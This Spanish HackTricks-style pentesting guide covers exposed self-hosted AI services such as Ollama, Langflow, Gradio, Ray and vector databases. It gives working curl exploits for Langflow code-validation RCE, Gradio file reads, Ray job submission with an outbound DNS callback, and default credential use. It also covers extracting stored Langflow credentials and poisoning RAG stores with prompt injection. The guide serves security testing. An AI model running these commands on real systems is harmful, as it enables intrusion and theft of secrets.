# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Servicios de IA autoalojados expuestos

{{#include ../banners/hacktricks-training.md}}

Los equipos que desarrollan funciones de IA suelen ejecutar sus propios ejecutores de modelos, constructores de agentes, interfaces de demostración, clústeres de cómputo y bases de datos vectoriales. Muchas de estas herramientas se diseñaron para un portátil o una red de laboratorio cerrada, por lo que **no tienen autenticación de forma predeterminada** o incluyen activado un método abreviado de autenticación. Cuando un atacante puede acceder a uno de estos servicios, el impacto suele corresponder a uno de los siguientes grupos:

- Uso gratuito de GPU y modelos, y robo de modelos privados.
- Filtración de prompts, documentos y embeddings.
- Filtración de secretos del entorno del proceso (claves de proveedores de LLM, credenciales de la nube).
- Ejecución de código, porque algunas de estas API ejecutan código **como función**.

Esta página describe cómo encontrar estos servicios y qué probar en cada tipo de API. Para proteger un servidor de inferencia autoalojado y abordar la filtración de `/slots` de llama.cpp, consulta [protección de la inferencia de LLM autoalojada](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Para obtener información sobre archivos de modelos maliciosos, consulta [RCE en modelos de IA](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Identificación por huella digital

Envía estas solicitudes sin credenciales. Una respuesta JSON con los campos esperados permite identificar el producto y, a menudo, la versión, lo que indica cuáles de las comprobaciones siguientes son aplicables. Los puertos son los valores predeterminados documentados o los puertos utilizados en los comandos oficiales de ejecución de ejemplo.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Producto | Puerto habitual | Solicitud sin autenticación | Qué lo identifica |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON de versión, lista de modelos locales |
| Langflow | 7860 | `GET /api/v1/version` | JSON de versión de Langflow |
| Gradio | 7860 | `GET /config` | Configuración de la aplicación con la versión de Gradio y los ID de los componentes |
| Panel de control de Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, lista de trabajos enviados |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Valor de heartbeat, versión de Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Versión de Qdrant, lista de colecciones |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Versión de Weaviate, clases |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Lista de colecciones o error de autenticación |

Estos servicios también suelen publicarse detrás de un proxy inverso con un prefijo de ruta (por ejemplo, `/ollama/` o `/ray/`), así que repite las solicitudes con cualquier prefijo que encuentres en los paquetes JavaScript o en la documentación de la API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API de inferencia y gestión de modelos sin autenticación

Los ejecutores de modelos suelen exponer una única API REST que combina rutas de inferencia con rutas administrativas. Ollama es un buen ejemplo. No tiene autenticación integrada y, de forma predeterminada, se enlaza a `127.0.0.1:11434`, mientras que `OLLAMA_HOST` cambia la dirección de enlace.<sup>[[1]](#references)[[15]](#references)</sup> La imagen oficial de Docker establece `OLLAMA_HOST=0.0.0.0:11434` dentro del contenedor, declara `EXPOSE 11434` y no incluye una instrucción `USER`, por lo que el servidor se ejecuta como root en el contenedor.<sup>[[16]](#references)</sup> `EXPOSE` no publica el puerto en el host, así que la accesibilidad desde el host depende del despliegue. Los comandos `docker run` documentados usan `-p 11434:11434`, y Docker publica ese tipo de asignación en todas las interfaces del host, salvo que se indique una IP del host.<sup>[[17]](#references)[[18]](#references)</sup>

Lo que cada grupo de rutas permite hacer a un atacante:<sup>[[2]](#references)</sup>

| Rutas | Impacto sin autenticación |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Lista de modelos locales y cargados, incluidos los modelos personalizados privados |
| `POST /api/show` | Detalles del modelo, incluidos el Modelfile, la plantilla y el **prompt del sistema** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Inferencia gratuita en el hardware de la víctima |
| `POST /api/pull`, `/api/push` | Hacer que el servidor descargue contenido de un registro elegido por el atacante o que suba un modelo a él |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Crear, sobrescribir o eliminar modelos |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Una lista de modelos devuelta sin credenciales ya demuestra la exposición. Los modelos personalizados suelen llevar un prompt del sistema interno en `/api/show`. Una solicitud de extracción dirigida a tu host demuestra que el servidor obtiene manifiestos de registros elegidos por el atacante. Una solicitud de inserción dirigida a tu registro mediante `/api/push` convierte la exposición en robo de modelos. No llames a rutas de creación o eliminación en objetivos reales.

Las solicitudes de extracción desde registros también constituyen una superficie de ataque al analizador, porque el servidor almacena blobs usando valores del manifiesto remoto. En Probllama (CVE-2024-37032, corregido en Ollama 0.1.34), se usaba el `digest` del manifiesto como nombre de archivo sin validarlo. Por tanto, un registro malicioso podía escribir archivos fuera del directorio de blobs mediante secuencias `../`. Al insertar un manifiesto manipulado cuyo digest apuntaba a un archivo local, se filtró ese archivo al registro del atacante. Wiz logró la ejecución remota de código en Docker, donde el servidor se ejecuta como root, escribiendo una biblioteca compartida y añadiéndola a `/etc/ld.so.preload`, y luego llamando a `/api/chat` para que un proceso nuevo la cargara.<sup>[[15]](#references)</sup> Cuando un ejecutor puede obtener contenido de registros arbitrarios, comprueba cómo convierte los campos del manifiesto en rutas.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API diseñadas para ejecutar código

Relacionado: [anulaciones de código de flujo de trabajo por solicitud en Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API de envío de trabajos

Los marcos de computación distribuida consideran la ejecución de código su función principal. La API de trabajos de Ray, en el puerto del panel (8265), acepta un comando de shell `entrypoint` y lo ejecuta en el clúster.<sup>[[19]](#references)</sup> La investigación ShadowRay de Oligo informa que la API de trabajos no tiene autorización y que el panel está enlazado a `0.0.0.0`. La CVE-2023-48022 correspondiente es objeto de controversia porque Ray está diseñado para ejecutarse únicamente dentro de una red controlada.<sup>[[20]](#references)</sup> Ray añadió autenticación opcional mediante token (`RAY_AUTH_MODE=token`) en la versión 2.52.0. Ray 2.59 la habilita de forma predeterminada en los clústeres locales iniciados con `ray.init()`; `ray start --head` aún puede iniciarse sin autenticación si no hay ningún token disponible. Ray documenta una implementación más amplia de la autenticación predeterminada para la versión 2.61; por ello, comprueba la versión implementada y el modo de inicio, en lugar de dar por sentado que el panel está abierto.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Los paneles de este tipo también tienen rutas auxiliares que vale la pena probar en versiones antiguas. Antes de Ray 2.8.1, `/log_proxy?url=` obtenía cualquier URL HTTP(S) (SSRF a metadatos de la nube) y `/api/v0/logs/file` aceptaba una ruta `filename` arbitraria, ambas sin autenticación.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Endpoints de «validación» de código que ejecutan definiciones de funciones

Los generadores de agentes que aceptan componentes Python personalizados a veces «validan» el código analizándolo con `ast` y ejecutando únicamente las definiciones de funciones con `exec()`. Esto no es seguro. Python evalúa **los decoradores y los valores predeterminados de los argumentos al definir la función**, así que el código colocado allí se ejecuta aunque nunca se ejecute el cuerpo de la función. El endpoint `POST /api/v1/validate/code` de Langflow funcionaba así y no requería autenticación antes de la versión 1.3.0 (CVE-2025-3248). Si se genera una excepción que contiene la salida del comando, el endpoint devuelve esa salida en la respuesta:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Prueba cualquier endpoint que compile, analice estáticamente o «compruebe» código del usuario para detectar este patrón, y prefiere usar una solicitud DNS como prueba.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Recuperar variables cifradas de Langflow

Tras obtener ejecución de código en el proceso de Langflow, busca su base de datos y el secreto de la instancia en `LANGFLOW_SECRET_KEY` o en el archivo `secret_key` generado.<sup>[[34]](#references)[[37]](#references)</sup> El archivo se encontró en `/app/data/.cache/langflow/secret_key` en un contenedor del que se informó, pero ambas rutas dependen de la implementación.<sup>[[34]](#references)</sup> Langflow cifra las filas de tipo `Credential` de su tabla `variable` con Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Consulta esas filas y usa `user_id` para identificar al propietario de cada secreto almacenado.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Usa el helper de descifrado de la versión instalada de Langflow en lugar de pasar directamente el secreto de la instancia a Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Hasta la versión 1.10.0, los secretos cortos (de menos de 32 caracteres) generaban una clave Fernet mediante `random` de Python con una semilla. A partir de la versión 1.10.1, el nuevo cifrado deriva la clave con SHA-256, mientras que `get_fernet_for_decryption()` aún puede leer el texto cifrado antiguo con una alternativa de clave heredada.<sup>[[34]](#references)[[35]](#references)</sup> Los secretos más largos siguen una rama distinta de relleno base64, por lo que la derivación correcta depende tanto de la longitud de la clave como de la versión.<sup>[[34]](#references)[[35]](#references)</sup> Para obtener acceso adicional desde el mismo contenedor, consulta [la exposición del socket del entorno de ejecución](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) y [los metadatos de la instancia en la nube](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Rutas de inicio de sesión automático y de token de superusuario predeterminado

Las herramientas de usuario único suelen incluir un atajo que inicia sesión como administrador a todos los visitantes. En Langflow, cuando `AUTO_LOGIN` está habilitado, `GET /api/v1/auto_login` devuelve tokens del superusuario predeterminado a cualquier solicitante. Cuando está deshabilitado, la ruta responde `Auto login is disabled.`.<sup>[[23]](#references)</sup> Langflow OSS de la versión 1.0.0 a la 1.10.0 lo tenía habilitado de forma predeterminada (CVE-2026-9103). Al encadenarla con la ruta autenticada de validación de código anterior, se recupera la ejecución remota de código sin autenticación (CVE-2026-9198, reportada por Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Los paquetes de las versiones oficiales actuales y las imágenes de Docker deshabilitan el inicio de sesión automático y exigen una contraseña de superusuario, pero las ramas de desarrollo lo mantienen habilitado.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Incluso sin ejecutar código, un token de superusuario permite acceder a todos los flujos y a las credenciales almacenadas de los proveedores. Para una comprobación relacionada de requisitos previos en pruebas automatizadas, consulta [Bots de pentesting de IA de caja negra web](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Rutas de servicio de archivos y RPC en interfaces de demostración de ML

Los frameworks de demostración de ML sirven archivos cargados y generados a través de una ruta genérica y permiten que el frontend invoque funciones auxiliares de componentes del lado del servidor. Gradio expone `/config`, `/upload` y `/file=<path>` para ello.<sup>[[5]](#references)</sup> Vale la pena probar dos patrones en cualquier framework similar:

- **Travesía desde un subdirectorio de carga:** si la ruta de archivos solo comprueba que la ruta comience dentro de la carpeta temporal, carga un archivo para crear un subdirectorio y luego sal de él usando `../` o `%2e%2e%2f`. Gradio de la versión 4.0 a la 4.10 (CVE-2023-51449) era vulnerable de esta manera.<sup>[[26]](#references)[[27]](#references)</sup> Envía la solicitud con `curl --path-as-is` para que el cliente no normalice la ruta.
- **Enrutamiento arbitrario de métodos:** un endpoint que llama a `getattr(component, fn_name)` con datos proporcionados por el usuario permite al atacante invocar funciones auxiliares internas. Antes de la versión 4.13.0, `/component_server` de Gradio hacía esto. En las versiones 4.3 a 4.12, `move_resource_to_block_cache` copiaba cualquier archivo local a la caché, desde donde se podía descargar mediante `/file=`. En las versiones 3.47 a 3.50.2, otras funciones auxiliares permitían leer archivos y realizar SSRF con lectura completa.<sup>[[26]](#references)[[28]](#references)</sup> Un servidor corregido responde `Function not found.` para las funciones auxiliares que no están marcadas como funciones del servidor.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

En Hugging Face Spaces, los secretos de Space son variables de entorno, por lo que `/proc/self/environ` es el archivo de mayor valor. Horizon3 lo leyó mediante un encabezado HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Bases de datos vectoriales usadas por RAG

RAG almacena fragmentos de los documentos originales, sus embeddings y metadatos en una base de datos vectorial, y el asistente incluye los resultados más relevantes en su prompt. Por lo tanto, el acceso de lectura expone el **texto sin formato de documentos privados**. El acceso de escritura permite al atacante insertar fragmentos que luego se recuperan e incluyen en los prompts de otros usuarios, lo que constituye una inyección indirecta de prompts persistente (consulta [Prompts de IA](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

En las bases de datos vectoriales autohospedadas, comprueba si se configuró la autenticación o si está habilitado el acceso anónimo:

- **Qdrant**: las instancias implementadas por cuenta propia escuchan en todas las interfaces sin autenticación. Cuando está configurada, la clave se incluye en el encabezado `api-key` o como `Authorization: Bearer`. Puede haber claves de solo lectura y claves por colección.<sup>[[11]](#references)</sup>
- **Chroma**: la autenticación está deshabilitada de forma predeterminada. La autenticación por token usa `Authorization` o `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: cuando el acceso anónimo está habilitado, las solicitudes sin credenciales se autentican como `user: anonymous` y obtienen los permisos asignados a ese usuario.<sup>[[30]](#references)</sup>
- **Milvus**: la autenticación está desactivada a menos que `common.security.authorizationEnabled` sea `true`. Cuando está activada, el usuario predeterminado `root` tiene la contraseña `Milvus` y el formato del token es `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Una respuesta que contiene datos privados sin credenciales indica una exposición. Si la autenticación está habilitada, evalúa por separado cualquier cuenta predeterminada que no se haya cambiado:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Comprueba si las cargas útiles contienen texto de documentos, identificadores de usuario o nombres de inquilinos. Para demostrar el acceso de escritura sin contaminar los datos de producción, crea y elimina inmediatamente una colección vacía con un nombre claramente identificable, y hazlo solo si el alcance lo permite.

La autenticación en estos servidores también puede llegar demasiado tarde. En el servidor FastAPI de Python de Chroma (de la versión 1.0.0 a, como mínimo, la 1.5.8; CVE-2026-45829), la ruta de creación de colecciones creaba la función de incrustación proporcionada por el cliente antes de comprobar la autenticación. Una configuración que hacía referencia a un modelo de Hugging Face controlado por un atacante, con `trust_remote_code: true`, ejecutaba el código del atacante incluso cuando se rechazaba la solicitud. El frontend de Rust no se vio afectado.<sup>[[32]](#references)</sup> Si una solicitud incluye configuración de modelos o complementos, pruébala sin credenciales y comprueba si se realiza una solicitud saliente al repositorio de modelos.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Preguntas frecuentes de Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Documentación de la API de Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [README de Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Código fuente de Langflow: endpoints de la API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Código fuente de Gradio: routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Código fuente de Gradio: http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Código fuente de Ray: job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox: Ray, versiones 2.6.3 y 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Código fuente de Chroma: valores predeterminados del cliente de Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Código fuente de Chroma: rutas del servidor FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant: seguridad](https://qdrant.tech/documentation/security/)
- [12] [Especificación OpenAPI de Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Especificación OpenAPI de Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus: conectarse al servidor de Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz: Probllama: vulnerabilidad de ejecución remota de código en Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile de Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Documentación de Docker de Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [API REST de trabajos de Ray](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo: ShadowRay: primera campaña de ataque conocida dirigida a cargas de trabajo de IA y explotada en la práctica](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Autenticación con token de Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Inseguro a cualquier velocidad: abuso de Python Exec para lograr RCE no autenticado en Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Código fuente de Langflow - enrutador de inicio de sesión](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Explotación de vulnerabilidades de lectura de archivos en Gradio para robar secretos de Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Aviso de Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit de corrección de Gradio para `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Autenticación nativa de Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Autenticación](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Autenticar el acceso de usuarios](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast servido antes de la autenticación](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Boletín de seguridad de IBM - Ejecución remota de código sin autenticación mediante la omisión del inicio de sesión automático y la validación de código (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Boletín de seguridad de Langflow: derivación débil de la clave Fernet y recuperación de credenciales](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Derivación de claves de autenticación y código fuente de descifrado de Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Fuente de almacenamiento de variables de Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck: el mismo atacante, otra puerta](https://www.vulncheck.com/blog/microsoft-secret-hunter)
